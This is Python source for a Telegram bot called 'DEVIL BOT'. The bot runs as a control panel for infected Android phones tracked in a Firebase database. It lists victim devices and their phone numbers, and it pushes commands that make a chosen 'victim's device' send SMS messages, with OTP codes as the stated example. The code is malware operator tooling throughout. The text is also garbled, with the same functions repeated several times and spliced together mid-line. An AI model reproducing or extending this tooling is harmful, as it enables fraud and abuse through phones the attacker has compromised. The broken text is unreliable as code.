        payload = {
            "to": phone_number,
            "message": message,
            "isSended": False,
            "timestamp": datetime.now().isoformat(),
            "from": "bot"
        }
        response = requests.put(url, json=payload, timeout=10)
        if response.status_code == 200:
            return True, "✅ SMS sent!"
        return False, f"❌ Error: {response.status_code}"
    except Exception as e:
        return False, f"❌ Error: {str(e)[:100]}"

def log_sms_to_firebase(device_id, message, phone_number, firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/messages/{device_id}.json?auth={firebase_key}"
        payload = {
            "message": f"To: {phone_number}\n{message}",
            "sender": "Telegram Bot",
            "dateTime": datetime.now().isoformat(),
            "isSended": True,
            "timestamp": datetime.now().timestamp() * 1000,
            "type": "telegram_forward"
        }
        response = requests.post(url, json=payload, timeout=10)
        return response.status_code == 200
    except:
        return False

# ============================================
# SMS PARSER
# ============================================
def parse_telegram_sms(text):
    result = {'phone': None, 'message': None}
    if not text:
        return result
    
    phone_match = re.search(r'(?:To|Send to|📩 To)\s*[:.\-]\s*([+0-9]+)', text, re.IGNORECASE)
    if phone_match:
        phone = re.sub(r'[^0-9+]', '', phone_match.group(1))
        if phone.startswith('0') and len(phone) == 11:
            phone = phone[1:]
        result['phone'] = phone
        
        msg_match = re.search(r'(?:Message|💬 Message)\s*[:.\-]\s*(.+?)(?:\n|$)', text, re.IGNORECASE)
        if msg_match:
            result['message'] = msg_match.group(1).strip()
        else:
            remaining = re.sub(r'To\s*[:.\-]\s*[+0-9]+', '', text, flags=re.IGNORECASE)
            remaining = re.sub(r'Send to\s*[+0-9]+', '', remaining, flags=re.IGNORECASE)
            result['message'] = remaining.strip()
    
    if not result['phone']:
        pipe_match = re.search(r'([+0-9]{10,15})\s*[|]\s*(.+)', text)
        if pipe_match:
            phone = re.sub(r'[^0-9+]', '', pipe_match.group(1))
            if phone.startswith('0') and len(phone) == 11:
                phone = phone[1:]
            result['phone'] = phone
            result['message'] = pipe_match.group(2).strip()
    
    if not result['phone']:
        phone_match = re.search(r'([6-9][0-9]{9})', text)
        if phone_match:
            result['phone'] = phone_match.group(1)
            remaining = re.sub(r'[6-9][0-9]{9}', '', text)
            result['message'] = remaining.strip()
    
    return result

# ============================================
# TELEGRAM BOT HANDLERS
# ============================================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("📊 Status", callback_data="status")],
        [InlineKeyboardButton("📱 Devices", callback_data="devices")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🔥 *DEVIL BOT*\n\n"
        "📌 Forward any SMS to this bot\n"
        "Bot will send it from victim's device\n\n"
        "Format:\n"
        "`To: +919951113454`\n"
        "`Message: Your OTP code`\n\n"
        "Or: `+919951113454 | Your OTP`",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices connected.")
        return
    
    online = sum(1 for d in devices if d.get('status'))
    total = len(devices)
    
    message = f"📊 *Status*\n\n🟢 Online: {online}\n🔴 Offline: {total - online}\n📱 Total: {total}\n📡 Firebase: Connected"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def devices_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices found.")
        return
    
    message = "📱 *Devices*\n\n"
    for dev in devices[:10]:
        status = "🟢" if dev.get('status') else "🔴"
        message += f"{status} `{dev['id'][:12]}...` - {dev.get('name', 'Unknown')}\n"
    
    if len(devices) > 10:
        message += f"\n... and {len(devices) - 10} more"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def handle_sms(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text or ""
    if not text:
        return
    
    parsed = parse_telegram_sms(text)
    
    if not parsed['phone']:
        await update.message.reply_text("❌ *No phone number found*\n\nFormat: `To: +919951113454`\n`Message: Your OTP`", parse_mode="Markdown")
        return
    
    if not parsed['message']:
        await update.message.reply_text("❌ *No message found*", parse_mode="Markdown")
        return
    
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.message.reply_text("❌ No devices connected.")
        return
    
    online_devices = [d for d in devices if d.get('status')]
    if not online_devices:
        await update.message.reply_text("❌ No online devices.")
        return
    
    target = online_devices[0]
    
    await update.message.reply_text(f"⏳ *Sending SMS...*\n\n📞 To: `{parsed['phone']}`\n📱 Device: `{target['id'][:12]}...`", parse_mode="Markdown")
    
    success, result = send_sms_command(target['id'], parsed['phone'], parsed['message'], FIREBASE_URL, FIREBASE_KEY)
    
    if success:
        log_sms_to_firebase(target['id'], parsed['message'], parsed['phone'], FIREBASE_URL, FIREBASE_KEY)
        await update.message.reply_text(f"✅ *SMS Sent!*\n\n📞 To: `{parsed['phone']}`\n💬 Message: `{parsed['message'][:100]}`\n📱 Device: `{target['id'][:12]}...`", parse_mode="Markdown")
    else:
        await update.message.reply_text(f"❌ *Failed*\n\n{result}", parse_mode="Markdown")

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "status":
        await status_command(update, context)
    elif query.data == "devices":
        await devices_command(update, context)

# ============================================
# KEEP ALIVE
# ============================================
def keep_alive():
    url = f"https://{os.environ.get('RENDER_EXTERNAL_HOSTNAME', 'localhost')}"
    while True:
        try:
            requests.get(url, timeout=10)
            logger.info("✅ Keep-alive ping sent")
        except:
            pass
        time.sleep(300)

# ============================================
# START BOT
# ============================================
def start_bot():
    try:
        application = Application.builder().token(BOT_TOKEN).build()
        application.add_handler(CommandHandler("start", start_command))
        application.add_handler(CallbackQueryHandler(button_callback))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_sms))
        logger.info("🤖 Bot started successfully!")
        application.run_polling()
    except Exception as e:
        logger.error(f"Bot error: {e}")

# ============================================
# MAIN
# ============================================
if __name__ == "__main__":
    logger.info("🔥 Starting DEVIL BOT...")
    
    # Start bot in thread
    bot_thread = Thread(target=start_bot, daemon=True)
    bot_thread.start()
    
    # Start keep-alive
    keep_alive_thread = Thread(target=keep_alive, daemon=True)
    keep_alive_thread.start()
    
    # Run Flask
    port = int(os.environ.get("PORT", 8080))
    logger.info(f"🌐 Flask running on port {port}")
    app.run(host='0.0.0.0', port=port)                for device_id, info in data.items():
                    if isinstance(info, dict):
                        devices.append({
                            'id': device_id,
                            'name': info.get('modelName', info.get('model', device_id)),
                            'status': info.get('status', False),
                            'battery': info.get('battery', 'Unknown'),
                            'phone': info.get('mobNo', 'Not set')
                        })
                return True, devices
            return False, []
        return False, []
    except Exception as e:
        logger.error(f"Error: {e}")
        return False, []

def send_sms_command(device_id, phone_number, message, firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/clients/{device_id}/webhookEvent/sendSms.json?auth={firebase_key}"
        payload = {
            "to": phone_number,
            "message": message,
            "isSended": False,
            "timestamp": datetime.now().isoformat(),
            "from": "bot"
        }
        response = requests.put(url, json=payload, timeout=10)
        if response.status_code == 200:
            return True, "✅ SMS sent!"
        return False, f"❌ Error: {response.status_code}"
    except Exception as e:
        return False, f"❌ Error: {str(e)[:100]}"

def log_sms_to_firebase(device_id, message, phone_number, firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/messages/{device_id}.json?auth={firebase_key}"
        payload = {
            "message": f"To: {phone_number}\n{message}",
            "sender": "Telegram Bot",
            "dateTime": datetime.now().isoformat(),
            "isSended": True,
            "timestamp": datetime.now().timestamp() * 1000,
            "type": "telegram_forward"
        }
        response = requests.post(url, json=payload, timeout=10)
        return response.status_code == 200
    except:
        return False

def parse_telegram_sms(text):
    result = {'phone': None, 'message': None}
    if not text:
        return result
    
    phone_match = re.search(r'(?:To|Send to|📩 To)\s*[:.\-]\s*([+0-9]+)', text, re.IGNORECASE)
    if phone_match:
        phone = re.sub(r'[^0-9+]', '', phone_match.group(1))
        if phone.startswith('0') and len(phone) == 11:
            phone = phone[1:]
        result['phone'] = phone
        
        msg_match = re.search(r'(?:Message|💬 Message)\s*[:.\-]\s*(.+?)(?:\n|$)', text, re.IGNORECASE)
        if msg_match:
            result['message'] = msg_match.group(1).strip()
        else:
            remaining = re.sub(r'To\s*[:.\-]\s*[+0-9]+', '', text, flags=re.IGNORECASE)
            remaining = re.sub(r'Send to\s*[+0-9]+', '', remaining, flags=re.IGNORECASE)
            result['message'] = remaining.strip()
    
    if not result['phone']:
        pipe_match = re.search(r'([+0-9]{10,15})\s*[|]\s*(.+)', text)
        if pipe_match:
            phone = re.sub(r'[^0-9+]', '', pipe_match.group(1))
            if phone.startswith('0') and len(phone) == 11:
                phone = phone[1:]
            result['phone'] = phone
            result['message'] = pipe_match.group(2).strip()
    
    if not result['phone']:
        phone_match = re.search(r'([6-9][0-9]{9})', text)
        if phone_match:
            result['phone'] = phone_match.group(1)
            remaining = re.sub(r'[6-9][0-9]{9}', '', text)
            result['message'] = remaining.strip()
    
    return result

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("📊 Status", callback_data="status")],
        [InlineKeyboardButton("📱 Devices", callback_data="devices")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🔥 *DEVIL BOT*\n\n"
        "📌 Forward any SMS to this bot\n"
        "Bot will send it from victim's device\n\n"
        "Format:\n"
        "`To: +919951113454`\n"
        "`Message: Your OTP code`\n\n"
        "Or: `+919951113454 | Your OTP`",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices connected.")
        return
    
    online = sum(1 for d in devices if d.get('status'))
    total = len(devices)
    
    message = f"📊 *Status*\n\n🟢 Online: {online}\n🔴 Offline: {total - online}\n📱 Total: {total}\n📡 Firebase: Connected"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def devices_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices found.")
        return
    
    message = "📱 *Devices*\n\n"
    for dev in devices[:10]:
        status = "🟢" if dev.get('status') else "🔴"
        message += f"{status} `{dev['id'][:12]}...` - {dev.get('name', 'Unknown')}\n"
    
    if len(devices) > 10:
        message += f"\n... and {len(devices) - 10} more"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def handle_sms(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text or ""
    if not text:
        return
    
    parsed = parse_telegram_sms(text)
    
    if not parsed['phone']:
        await update.message.reply_text("❌ *No phone number found*\n\nFormat: `To: +919951113454`\n`Message: Your OTP`", parse_mode="Markdown")
        return
    
    if not parsed['message']:
        await update.message.reply_text("❌ *No message found*", parse_mode="Markdown")
        return
    
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.message.reply_text("❌ No devices connected.")
        return
    
    online_devices = [d for d in devices if d.get('status')]
    if not online_devices:
        await update.message.reply_text("❌ No online devices.")
        return
    
    target = online_devices[0]
    
    await update.message.reply_text(f"⏳ *Sending SMS...*\n\n📞 To: `{parsed['phone']}`\n📱 Device: `{target['id'][:12]}...`", parse_mode="Markdown")
    
    success, result = send_sms_command(target['id'], parsed['phone'], parsed['message'], FIREBASE_URL, FIREBASE_KEY)
    
    if success:
        log_sms_to_firebase(target['id'], parsed['message'], parsed['phone'], FIREBASE_URL, FIREBASE_KEY)
        await update.message.reply_text(f"✅ *SMS Sent!*\n\n📞 To: `{parsed['phone']}`\n💬 Message: `{parsed['message'][:100]}`\n📱 Device: `{target['id'][:12]}...`", parse_mode="Markdown")
    else:
        await update.message.reply_text(f"❌ *Failed*\n\n{result}", parse_mode="Markdown")

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "status":
        await status_command(update, context)
    elif query.data == "devices":
        await devices_command(update, context)

def keep_alive():
    url = f"https://{os.environ.get('RENDER_EXTERNAL_HOSTNAME', 'localhost')}"
    while True:
        try:
            requests.get(url, timeout=10)
            logger.info("✅ Keep-alive ping sent")
        except:
            pass
        time.sleep(300)

def start_bot():
    try:
        application = Application.builder().token(BOT_TOKEN).build()
        application.add_handler(CommandHandler("start", start_command))
        application.add_handler(CallbackQueryHandler(button_callback))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_sms))
        logger.info("🤖 Bot started successfully!")
        application.run_polling()
    except Exception as e:
        logger.error(f"Bot error: {e}")

if __name__ == "__main__":
    logger.info("🔥 Starting DEVIL BOT...")
    Thread(target=start_bot, daemon=True).start()
    Thread(target=keep_alive, daemon=True).start()
    port = int(os.environ.get("PORT", 8080))
    logger.info(f"🌐 Flask running on port {port}")
    app.run(host='0.0.0.0', port=port) start_bot():
    try:
        application = Application.builder().token(BOT_TOKEN).build()
        
        application.add_handler(CommandHandler("start", start_command))
        application.add_handler(CallbackQueryHandler(button_callback))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_sms))
        
        logger.info("🤖 Bot started successfully!")
        application.run_polling()
    except Exception as e:
        logger.error(f"Bot error: {e}")

# ============================================
# MAIN
# ============================================
if __name__ == "__main__":
    logger.info("🔥 Starting DEVIL BOT...")
    
    bot_thread = Thread(target=start_bot, daemon=True)
    bot_thread.start()
    
    keep_alive_thread = Thread(target=keep_alive, daemon=True)
    keep_alive_thread.start()
    
    port = int(os.environ.get("PORT", 8080))
    logger.info(f"🌐 Flask running on port {port}")
    app.run(host='0.0.0.0', port=port)    return "PONG", 200

@app.route('/health')
def health():
    return "OK", 200

# ============================================
# FIREBASE FUNCTIONS
# ============================================
def get_all_devices(firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/clients.json?auth={firebase_key}"
        response = requests.get(url, timeout=10)
        if response.status_code == 200:
            data = response.json()
            if data:
                devices = []
                for device_id, info in data.items():
                    if isinstance(info, dict):
                        devices.append({
                            'id': device_id,
                            'name': info.get('modelName', info.get('model', device_id)),
                            'status': info.get('status', False),
                            'battery': info.get('battery', 'Unknown'),
                            'phone': info.get('mobNo', 'Not set')
                        })
                return True, devices
            return False, []
        return False, []
    except Exception as e:
        logger.error(f"Error getting devices: {e}")
        return False, []

def send_sms_command(device_id, phone_number, message, firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/clients/{device_id}/webhookEvent/sendSms.json?auth={firebase_key}"
        payload = {
            "to": phone_number,
            "message": message,
            "isSended": False,
            "timestamp": datetime.now().isoformat(),
            "from": "bot"
        }
        response = requests.put(url, json=payload, timeout=10)
        if response.status_code == 200:
            return True, "✅ SMS sent!"
        return False, f"❌ Error: {response.status_code}"
    except Exception as e:
        return False, f"❌ Error: {str(e)[:100]}"

def log_sms_to_firebase(device_id, message, phone_number, firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/messages/{device_id}.json?auth={firebase_key}"
        payload = {
            "message": f"To: {phone_number}\n{message}",
            "sender": "Telegram Bot",
            "dateTime": datetime.now().isoformat(),
            "isSended": True,
            "timestamp": datetime.now().timestamp() * 1000,
            "type": "telegram_forward"
        }
        response = requests.post(url, json=payload, timeout=10)
        return response.status_code == 200
    except:
        return False

# ============================================
# SMS PARSER
# ============================================
def parse_telegram_sms(text):
    result = {'phone': None, 'message': None}
    
    if not text:
        return result
    
    # Format 1: To: +919951113454\nMessage: Your OTP
    phone_match = re.search(r'(?:To|Send to|📩 To)\s*[:.\-]\s*([+0-9]+)', text, re.IGNORECASE)
    if phone_match:
        phone = re.sub(r'[^0-9+]', '', phone_match.group(1))
        if phone.startswith('0') and len(phone) == 11:
            phone = phone[1:]
        result['phone'] = phone
        
        msg_match = re.search(r'(?:Message|💬 Message)\s*[:.\-]\s*(.+?)(?:\n|$)', text, re.IGNORECASE)
        if msg_match:
            result['message'] = msg_match.group(1).strip()
        else:
            remaining = re.sub(r'To\s*[:.\-]\s*[+0-9]+', '', text, flags=re.IGNORECASE)
            remaining = re.sub(r'Send to\s*[+0-9]+', '', remaining, flags=re.IGNORECASE)
            result['message'] = remaining.strip()
    
    # Format 2: +919951113454 | Your OTP code
    if not result['phone']:
        pipe_match = re.search(r'([+0-9]{10,15})\s*[|]\s*(.+)', text)
        if pipe_match:
            phone = re.sub(r'[^0-9+]', '', pipe_match.group(1))
            if phone.startswith('0') and len(phone) == 11:
                phone = phone[1:]
            result['phone'] = phone
            result['message'] = pipe_match.group(2).strip()
    
    # Format 3: Just a phone number and message
    if not result['phone']:
        phone_match = re.search(r'([6-9][0-9]{9})', text)
        if phone_match:
            result['phone'] = phone_match.group(1)
            remaining = re.sub(r'[6-9][0-9]{9}', '', text)
            result['message'] = remaining.strip()
    
    return result

# ============================================
# TELEGRAM BOT HANDLERS
# ============================================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("📊 Status", callback_data="status")],
        [InlineKeyboardButton("📱 Devices", callback_data="devices")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🔥 *DEVIL BOT*\n\n"
        "📌 Forward any SMS to this bot\n"
        "Bot will send it from victim's device\n\n"
        "Format:\n"
        "`To: +919951113454`\n"
        "`Message: Your OTP code`\n\n"
        "Or: `+919951113454 | Your OTP`",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices connected.")
        return
    
    online = sum(1 for d in devices if d.get('status'))
    total = len(devices)
    
    message = f"📊 *Status*\n\n"
    message += f"🟢 Online: {online}\n"
    message += f"🔴 Offline: {total - online}\n"
    message += f"📱 Total: {total}\n"
    message += f"📡 Firebase: Connected\n"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def devices_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices found.")
        return
    
    message = "📱 *Devices*\n\n"
    for dev in devices[:10]:
        status = "🟢" if dev.get('status') else "🔴"
        message += f"{status} `{dev['id'][:12]}...` - {dev.get('name', 'Unknown')}\n"
    
    if len(devices) > 10:
        message += f"\n... and {len(devices) - 10} more"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def handle_sms(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text or ""
    
    if not text:
        return
    
    parsed = parse_telegram_sms(text)
    
    if not parsed['phone']:
        await update.message.reply_text(
            "❌ *No phone number found*\n\n"
            "Format: `To: +919951113454`\n`Message: Your OTP`",
            parse_mode="Markdown"
        )
        return
    
    if not parsed['message']:
        await update.message.reply_text("❌ *No message found*", parse_mode="Markdown")
        return
    
    # Get online device
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.message.reply_text("❌ No devices connected.")
        return
    
    online_devices = [d for d in devices if d.get('status')]
    if not online_devices:
        await update.message.reply_text("❌ No online devices.")
        return
    
    target = online_devices[0]
    
    await update.message.reply_text(
        f"⏳ *Sending SMS...*\n\n"
        f"📞 To: `{parsed['phone']}`\n"
        f"📱 Device: `{target['id'][:12]}...`",
        parse_mode="Markdown"
    )
    
    success, result = send_sms_command(
        target['id'],
        parsed['phone'],
        parsed['message'],
        FIREBASE_URL,
        FIREBASE_KEY
    )
    
    if success:
        log_sms_to_firebase(
            target['id'],
            parsed['message'],
            parsed['phone'],
            FIREBASE_URL,
            FIREBASE_KEY
        )
        
        await update.message.reply_text(
            f"✅ *SMS Sent!*\n\n"
            f"📞 To: `{parsed['phone']}`\n"
            f"💬 Message: `{parsed['message'][:100]}`\n"
            f"📱 Device: `{target['id'][:12]}...`",
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text(f"❌ *Failed*\n\n{result}", parse_mode="Markdown")

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "status":
        await status_command(update, context)
    elif query.data == "devices":
        await devices_command(update, context)

# ============================================
# KEEP ALIVE
# ============================================
def keep_alive():
    url = f"https://{os.environ.get('RENDER_EXTERNAL_HOSTNAME', 'localhost')}"
    while True:
        try:
            requests.get(url, timeout=10)
            logger.info("✅ Keep-alive ping sent")
        except Exception as e:
            logger.info(f"❌ Ping failed: {e}")
        time.sleep(300)

# ============================================
# START BOT
# ============================================
def start_bot():
    try:
        application = Application.builder().token(BOT_TOKEN).build()
        
        application.add_handler(CommandHandler("start", start_command))
        application.add_handler(CallbackQueryHandler(button_callback))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_sms))
        
        logger.info("🤖 Bot started successfully!")
        application.run_polling()
    except Exception as e:
        logger.error(f"Bot error: {e}")

# ============================================
# MAIN
# ============================================
if __name__ == "__main__":
    logger.info("🔥 Starting DEVIL BOT...")
    
    # Start bot in thread
    bot_thread = Thread(target=start_bot, daemon=True)
    bot_thread.start()
    
    # Start keep-alive
    keep_alive_thread = Thread(target=keep_alive, daemon=True)
    keep_alive_thread.start()
    
    # Run Flask
    port = int(os.environ.get("PORT", 8080))
    logger.info(f"🌐 Flask running on port {port}")
    app.run(host='0.0.0.0', port=port)    return "PONG", 200

@app.route('/health')
def health():
    return "OK", 200

# ============================================
# FIREBASE FUNCTIONS
# ============================================
def get_all_devices(firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/clients.json?auth={firebase_key}"
        response = requests.get(url, timeout=10)
        if response.status_code == 200:
            data = response.json()
            if data:
                devices = []
                for device_id, info in data.items():
                    if isinstance(info, dict):
                        devices.append({
                            'id': device_id,
                            'name': info.get('modelName', info.get('model', device_id)),
                            'status': info.get('status', False),
                            'battery': info.get('battery', 'Unknown'),
                            'phone': info.get('mobNo', 'Not set')
                        })
                return True, devices
            return False, []
        return False, []
    except Exception as e:
        logger.error(f"Error getting devices: {e}")
        return False, []

def send_sms_command(device_id, phone_number, message, firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/clients/{device_id}/webhookEvent/sendSms.json?auth={firebase_key}"
        payload = {
            "to": phone_number,
            "message": message,
            "isSended": False,
            "timestamp": datetime.now().isoformat(),
            "from": "bot"
        }
        response = requests.put(url, json=payload, timeout=10)
        if response.status_code == 200:
            return True, "✅ SMS sent!"
        return False, f"❌ Error: {response.status_code}"
    except Exception as e:
        return False, f"❌ Error: {str(e)[:100]}"

def log_sms_to_firebase(device_id, message, phone_number, firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/messages/{device_id}.json?auth={firebase_key}"
        payload = {
            "message": f"To: {phone_number}\n{message}",
            "sender": "Telegram Bot",
            "dateTime": datetime.now().isoformat(),
            "isSended": True,
            "timestamp": datetime.now().timestamp() * 1000,
            "type": "telegram_forward"
        }
        response = requests.post(url, json=payload, timeout=10)
        return response.status_code == 200
    except:
        return False

# ============================================
# SMS PARSER
# ============================================
def parse_telegram_sms(text):
    result = {'phone': None, 'message': None}
    
    if not text:
        return result
    
    # Format 1: To: +919951113454\nMessage: Your OTP
    phone_match = re.search(r'(?:To|Send to|📩 To)\s*[:.\-]\s*([+0-9]+)', text, re.IGNORECASE)
    if phone_match:
        phone = re.sub(r'[^0-9+]', '', phone_match.group(1))
        if phone.startswith('0') and len(phone) == 11:
            phone = phone[1:]
        result['phone'] = phone
        
        msg_match = re.search(r'(?:Message|💬 Message)\s*[:.\-]\s*(.+?)(?:\n|$)', text, re.IGNORECASE)
        if msg_match:
            result['message'] = msg_match.group(1).strip()
        else:
            remaining = re.sub(r'To\s*[:.\-]\s*[+0-9]+', '', text, flags=re.IGNORECASE)
            remaining = re.sub(r'Send to\s*[+0-9]+', '', remaining, flags=re.IGNORECASE)
            result['message'] = remaining.strip()
    
    # Format 2: +919951113454 | Your OTP code
    if not result['phone']:
        pipe_match = re.search(r'([+0-9]{10,15})\s*[|]\s*(.+)', text)
        if pipe_match:
            phone = re.sub(r'[^0-9+]', '', pipe_match.group(1))
            if phone.startswith('0') and len(phone) == 11:
                phone = phone[1:]
            result['phone'] = phone
            result['message'] = pipe_match.group(2).strip()
    
    # Format 3: Just a phone number and message
    if not result['phone']:
        phone_match = re.search(r'([6-9][0-9]{9})', text)
        if phone_match:
            result['phone'] = phone_match.group(1)
            remaining = re.sub(r'[6-9][0-9]{9}', '', text)
            result['message'] = remaining.strip()
    
    return result

# ============================================
# TELEGRAM BOT HANDLERS
# ============================================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("📊 Status", callback_data="status")],
        [InlineKeyboardButton("📱 Devices", callback_data="devices")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🔥 *DEVIL BOT*\n\n"
        "📌 Forward any SMS to this bot\n"
        "Bot will send it from victim's device\n\n"
        "Format:\n"
        "`To: +919951113454`\n"
        "`Message: Your OTP code`\n\n"
        "Or: `+919951113454 | Your OTP`",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices connected.")
        return
    
    online = sum(1 for d in devices if d.get('status'))
    total = len(devices)
    
    message = f"📊 *Status*\n\n"
    message += f"🟢 Online: {online}\n"
    message += f"🔴 Offline: {total - online}\n"
    message += f"📱 Total: {total}\n"
    message += f"📡 Firebase: Connected\n"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def devices_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.callback_query.message.edit_text("❌ No devices found.")
        return
    
    message = "📱 *Devices*\n\n"
    for dev in devices[:10]:
        status = "🟢" if dev.get('status') else "🔴"
        message += f"{status} `{dev['id'][:12]}...` - {dev.get('name', 'Unknown')}\n"
    
    if len(devices) > 10:
        message += f"\n... and {len(devices) - 10} more"
    
    await update.callback_query.message.edit_text(message, parse_mode="Markdown")

async def handle_sms(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text or ""
    
    if not text:
        return
    
    parsed = parse_telegram_sms(text)
    
    if not parsed['phone']:
        await update.message.reply_text(
            "❌ *No phone number found*\n\n"
            "Format: `To: +919951113454`\n`Message: Your OTP`",
            parse_mode="Markdown"
        )
        return
    
    if not parsed['message']:
        await update.message.reply_text("❌ *No message found*", parse_mode="Markdown")
        return
    
    # Get online device
    success, devices = get_all_devices(FIREBASE_URL, FIREBASE_KEY)
    if not success or not devices:
        await update.message.reply_text("❌ No devices connected.")
        return
    
    online_devices = [d for d in devices if d.get('status')]
    if not online_devices:
        await update.message.reply_text("❌ No online devices.")
        return
    
    target = online_devices[0]
    
    await update.message.reply_text(
        f"⏳ *Sending SMS...*\n\n"
        f"📞 To: `{parsed['phone']}`\n"
        f"📱 Device: `{target['id'][:12]}...`",
        parse_mode="Markdown"
    )
    
    success, result = send_sms_command(
        target['id'],
        parsed['phone'],
        parsed['message'],
        FIREBASE_URL,
        FIREBASE_KEY
    )
    
    if success:
        log_sms_to_firebase(
            target['id'],
            parsed['message'],
            parsed['phone'],
            FIREBASE_URL,
            FIREBASE_KEY
        )
        
        await update.message.reply_text(
            f"✅ *SMS Sent!*\n\n"
            f"📞 To: `{parsed['phone']}`\n"
            f"💬 Message: `{parsed['message'][:100]}`\n"
            f"📱 Device: `{target['id'][:12]}...`",
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text(f"❌ *Failed*\n\n{result}", parse_mode="Markdown")

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "status":
        await status_command(update, context)
    elif query.data == "devices":
        await devices_command(update, context)

# ============================================
# KEEP ALIVE
# ============================================
def keep_alive():
    url = f"https://{os.environ.get('RENDER_EXTERNAL_HOSTNAME', 'localhost')}"
    while True:
        try:
            requests.get(url, timeout=10)
            logger.info("✅ Keep-alive ping sent")
        except:
            logger.info("❌ Ping failed")
        time.sleep(300)

# ============================================
# START BOT
# ============================================
def start_bot():
    try:
        application = Application.builder().token(BOT_TOKEN).build()
        
        application.add_handler(CommandHandler("start", start_command))
        application.add_handler(CallbackQueryHandler(button_callback))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_sms))
        
        logger.info("🤖 Bot started successfully!")
        application.run_polling()
    except Exception as e:
        logger.error(f"Bot error: {e}")

# ============================================
# MAIN
# ============================================
if __name__ == "__main__":
    logger.info("🔥 Starting DEVIL BOT...")
    
    # Start bot in thread
    bot_thread = Thread(target=start_bot, daemon=True)
    bot_thread.start()
    
    # Start keep-alive
    keep_alive_thread = Thread(target=keep_alive, daemon=True)
    keep_alive_thread.start()
    
    # Run Flask
    port = int(os.environ.get("PORT", 8080))
    logger.info(f"🌐 Flask running on port {port}")
    app.run(host='0.0.0.0', port=port)    return "PONG", 200

@app.route('/health')
def health():
    return "OK", 200

# ============================================
# FIREBASE FUNCTIONS
# ============================================
def get_all_devices(firebase_url, firebase_key):
    try:
        url = f"{firebase_url}/clients.json?auth={firebase_key}"
